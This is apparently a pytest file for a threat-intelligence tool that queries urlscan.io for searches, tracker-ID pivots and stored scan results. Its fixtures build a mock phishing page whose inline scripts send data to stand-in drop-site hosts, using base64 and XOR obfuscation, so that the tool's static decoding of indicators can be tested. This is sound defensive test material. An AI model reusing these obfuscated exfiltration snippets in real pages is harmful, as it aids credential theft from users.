"""urlscan.io: search, tracker-ID queries, zero hits, distinct, stored results."""

from __future__ import annotations

import base64
import hashlib
import json

import pytest
import requests

from conftest import FakeTor, make_response
from helpers import assert_no_secrets, FAKE_KEYS, TARGET_DOMAIN, TARGET_IP
from stealthops import extract
from stealthops.service import StealthService


@pytest.fixture
def keyed(monkeypatch, isolated_env):  # noqa: ANN001
    for name, value in FAKE_KEYS.items():
        monkeypatch.setenv(name, value)


SEARCH_BODY = {"total": 3, "has_more": True, "results": [
    {"_id": "uuid-1", "sort": [1700000000000, "uuid-1"],
     "task": {"time": "2026-12-01T00:00:00Z", "url": f"https://{TARGET_DOMAIN}/"},
     "page": {"url": f"https://{TARGET_DOMAIN}/login", "domain": TARGET_DOMAIN, "ip": TARGET_IP,
              "asn": "AS64500", "title": "Sign in", "status": "200"}},
]}


UUID = "01a23493-69dc-7349-8ef7-67d05ebf7081"


EXFIL = "https://collect.drop-site.example/p.php"


ENC = base64.b64encode(EXFIL.encode()).decode()


MAIN = (f'<html><head><title>Sign in</title></head><body><form><input type="password" name="pw"></form>'
        f'<script>var u = atob("{ENC}"); fetch(u);</script>'
        f'<script src="https://{TARGET_DOMAIN}/kit.js"></script></body></html>').encode()


SCRIPT = ("var k=[" + ",".join(str(ord(c) ^ 0x2a) for c in "https://panel.drop-site.example/x")
          + "].map(function(x){return String.fromCharCode(x^0x2a)}).join('');").encode()


LIB = b"/* jquery */"


H_MAIN, H_SCRIPT, H_LIB = (hashlib.sha256(b).hexdigest() for b in (MAIN, SCRIPT, LIB))


RESULT = {
    "task": {"time": "2026-12-01T10:00:00Z", "url": f"https://{TARGET_DOMAIN}/", "visibility": "public"},
    "page": {"url": f"https://{TARGET_DOMAIN}/", "domain": TARGET_DOMAIN, "apexDomain": TARGET_DOMAIN, "ip": TARGET_IP,
             "asn": "AS64500", "title": "Sign in", "status": "200"},
    "verdicts": {"overall": {"score": 100, "malicious": True, "categories": ["phishing"], "brands": ["ExampleBank"]},
                 "engines": {"maliciousTotal": 1}, "community": {"votesMalicious": 0}},
    "lists": {"domains": [TARGET_DOMAIN, "code.jquery.com"], "ips": [TARGET_IP], "linkDomains": ["help.example"],
              "urls": [f"https://{TARGET_DOMAIN}/"], "certificates": [], "hashes": [H_MAIN]},
    "data": {"requests": [
        {"request": {"type": "Document", "request": {"url": f"https://{TARGET_DOMAIN}/", "method": "GET"}},
         "response": {"hash": H_MAIN, "size": len(MAIN), "response": {"status": 200, "mimeType": "text/html",
                                                                       "remoteIPAddress": TARGET_IP}},
         "requests": [{"request": {"url": f"http://{TARGET_DOMAIN}/"}}]},
        {"request": {"type": "Script", "request": {"url": f"https://{TARGET_DOMAIN}/kit.js"}},
         "response": {"hash": H_SCRIPT, "size": len(SCRIPT), "response": {"status": 200}}},
        {"request": {"type": "Script", "request": {"url": "https://code.jquery.com/jquery.min.js"}},
         "response": {"hash": H_LIB, "size": len(LIB), "response": {"status": 200}}}],
        "inputTypes": ["password"], "inputNames": ["pw"], "links": [], "console": []},
    "meta": {"processors": {"wappa": {"data": [{"app": "jQuery"}]}}},
}


def responder(m, url, kw):  # noqa: ANN001
    if "/api/v1/result/" in url:
        return make_response(url, 200, RESULT)
    if "/dom/" in url:
        return make_response(url, 200, MAIN, content_type="text/plain")
    for h, body in ((H_MAIN, MAIN), (H_SCRIPT, SCRIPT), (H_LIB, LIB)):
        if f"/responses/{h}/" in url:
            return make_response(url, 200, body, content_type="text/plain")
    return make_response(url, 404, {})


class TestUrlscanSearch:
    def test_search_and_cursor(self, netjail, svc, keyed) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, SEARCH_BODY)
        out = svc.urlscan_search(f"domain:{TARGET_DOMAIN}", limit=10)
        assert "error" not in out
        data = out["results"]["urlscan"]["data"]
        assert data["scans"][0]["title"] == "Sign in"
        assert out["next_cursor"] == "1700000000000,uuid-1"
        assert ("ip", TARGET_IP) in {(e["type"], e["value"]) for e in out["entities"]}
        # only urlscan's search API was contacted, never the target, never a submission
        assert {c.host for c in netjail.calls} == {"urlscan.io"}
        assert all("/search/" in c.url and c.method == "GET" for c in netjail.calls)
        assert_no_secrets(str(out))
        netjail.calls.clear()
        svc.urlscan_search(f"domain:{TARGET_DOMAIN}", limit=10, cursor="1700000000000,uuid-1")
        assert "search_after=1700000000000" in netjail.calls[0].url

    def test_cached(self, netjail, svc, keyed) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, SEARCH_BODY)
        svc.urlscan_search("page.title:x")
        n = len(netjail.calls)
        assert svc.urlscan_search("page.title:x")["results"]["urlscan"]["cached_at"]
        assert len(netjail.calls) == n

    def test_missing_key(self, netjail, svc) -> None:  # noqa: ANN001
        out = svc.urlscan_search("domain:x.example")
        assert out["error"] == "missing_api_key" and netjail.calls == []


class TestUrlscanTrackers:
    @pytest.mark.parametrize("value,query,verified", [
        ("G-TEST1234AB", 'filename:"js?id=G-TEST1234AB"', True),
        ("GTM-TEST12", 'filename:"gtm.js?id=GTM-TEST12"', True),
        ("AW-123456789", 'filename:"js?id=AW-123456789"', True),
        ("ca-pub-1234567890123456", 'filename:"adsbygoogle.js?client=ca-pub-1234567890123456"', False),
        ("UA-1234-1", None, False),
    ])
    def test_query_mapping(self, value, query, verified) -> None:  # noqa: ANN001
        assert extract.urlscan_tracker_query(value) == (query, verified)

    def test_trackers_carry_pivot_query(self) -> None:
        found = extract.find_trackers("gtag('config','G-AB12CD34EF'); <!-- GTM-5XYZ12 -->")
        by = {t["value"]: t.get("urlscan_query") for t in found}
        assert by["G-AB12CD34EF"] == 'filename:"js?id=G-AB12CD34EF"' and by["GTM-5XYZ12"] == 'filename:"gtm.js?id=GTM-5XYZ12"'

    def test_bare_id_rewritten(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, {"total": 2, "results": []})
        out = svc_keyed.urlscan_search("G-TEST1234AB")
        assert out["target"] == 'filename:"js?id=G-TEST1234AB"' and out["query_rewritten_from"] == "G-TEST1234AB"
        assert "filename%3A%22js%3Fid%3DG-TEST1234AB%22" in netjail.calls[0].url

    def test_unrewritable_tracker_zero_hits_warns(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, {"total": 0, "results": []})
        out = svc_keyed.urlscan_search("UA-1234567-1")
        assert any("tracker-shaped query returned nothing" in w for w in out["warnings"])

    def test_normal_query_untouched(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, {"total": 0, "results": []})
        out = svc_keyed.urlscan_search(f"domain:{TARGET_DOMAIN}")
        assert out["target"] == f"domain:{TARGET_DOMAIN}" and "query_rewritten_from" not in out
        assert not any("tracker-shaped" in w for w in out["warnings"])


class TestUrlscanZeroHits:
    @pytest.fixture
    def svc(self, isolated_env, monkeypatch):  # noqa: ANN001
        for k, v in FAKE_KEYS.items():
            monkeypatch.setenv(k, v)
        return StealthService(tor_engine=FakeTor(up=True), load_keystore=False)

    def test_rewritten_zero_suggests_gtm_and_alternatives(self, netjail, svc) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, {"total": 0, "results": []})
        warnings = " ".join(svc.urlscan_search("G-TEST1234AB")["warnings"])
        assert "GTM container" in warnings and "hash:" in warnings and "page.title:" in warnings

    def test_meta_pixel_zero_warns(self, netjail, svc) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, {"total": 0, "results": []})
        warnings = " ".join(svc.urlscan_search("123456789012345")["warnings"])
        assert "Meta pixel" in warnings and "domain:" in warnings

    def test_count_ceiling(self, netjail, svc) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, {"total": 10000, "results": []})
        assert any("count ceiling" in w for w in svc.urlscan_search(f"domain:{TARGET_DOMAIN}")["warnings"])


class TestUrlscanDistinct:
    def _scans(self):  # noqa: ANN202
        rows = []
        for i, dom in enumerate(["a.example", "a.example", "b.example", "a.example"]):
            rows.append({"_id": f"u{i}", "task": {"time": f"2026-0{i + 1}-01T00:00:00Z", "url": f"https://{dom}/"},
                         "page": {"domain": dom, "apexDomain": dom, "ip": "192.0.2.1", "url": f"https://{dom}/"},
                         "result": f"https://urlscan.io/api/v1/result/u{i}/", "sort": [i, f"u{i}"]})
        return {"total": 4, "results": rows}

    def test_groups_by_domain(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = lambda m, url, kw: make_response(url, 200, self._scans())
        out = svc_keyed.urlscan_search(f"page.ip:192.0.2.1", distinct="domain")
        block = out["distinct"]
        assert block["values"] == 2 and block["groups"][0]["value"] == "a.example" and block["groups"][0]["scans"] == 3
        assert block["groups"][0]["first_scan"].startswith("2026-01") and block["groups"][0]["last_scan"].startswith("2026-04")
        assert any("this page only" in w for w in out["warnings"])

    def test_invalid_distinct_makes_no_call(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        assert "distinct must be" in svc_keyed.urlscan_search("domain:x.example", distinct="asn")["error"]
        assert netjail.calls == []


class TestUrlscanResult:
    def test_full_analysis(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = responder
        out = svc_keyed.urlscan_result(f"https://urlscan.io/result/{UUID}/")
        assert not out.get("error") and out["target"] == UUID
        d = out["results"]["urlscan"]["data"]
        assert d["verdict"]["malicious"] is True and d["redirect_chain"] == [f"http://{TARGET_DOMAIN}/"]
        assert d["common_library_scripts_skipped"] == 1 and d["scripts_analyzed"] == 1
        assert not any(H_LIB in c.url for c in netjail.calls)
        assert all("urlscan.io" in c.host for c in netjail.calls)  # never the site itself
        main = next(a for a in d["analysis"] if a["source"] == "main document")
        assert main["fingerprints"]["title"] == "Sign in"
        ents = {(e["type"], e["value"]): e for e in out["entities"]}
        assert ents[("url", EXFIL)]["extracted_from"] == "decoded_inline_payload"
        assert ents[("domain", "panel.drop-site.example")]["extracted_from"] == "decoded_inline_payload"
        assert ("domain", "help.example") in ents and ("domain", TARGET_DOMAIN) in ents
        assert out["entities"][0].get("extracted_from") == "decoded_inline_payload"
        w = " ".join(out["warnings"])
        assert "password field" in w and "malicious" in w and "decoded statically" in w
        assert_no_secrets(json.dumps(out))

    def test_cached_second_call(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = responder
        svc_keyed.urlscan_result(UUID)
        n = len(netjail.calls)
        again = svc_keyed.urlscan_result(UUID)
        assert len(netjail.calls) == n and again["results"]["urlscan"]["cached_at"]

    def test_no_dom_no_scripts(self, netjail, svc_keyed) -> None:  # noqa: ANN001
        netjail.responder = responder
        out = svc_keyed.urlscan_result(UUID, dom=False, scripts=False)
        assert [a["source"] for a in out["results"]["urlscan"]["data"]["analysis"]] == ["main document"]
        assert not any("/dom/" in c.url or H_SCRIPT in c.url for c in netjail.calls)

    def test_errors(self, netjail, svc_keyed, monkeypatch) -> None:  # noqa: ANN001
        assert "uuid" in svc_keyed.urlscan_result("not-a-uuid")["error"]
        netjail.responder = lambda m, url, kw: make_response(url, 404, {})
        assert "scan_not_found" in svc_keyed.urlscan_result(UUID)["error"]
        for k in FAKE_KEYS:
            monkeypatch.delenv(k, raising=False)
        bare = StealthService(tor_engine=FakeTor(up=True), load_keystore=False)
        assert bare.urlscan_result(UUID)["error"] == "missing_api_key"
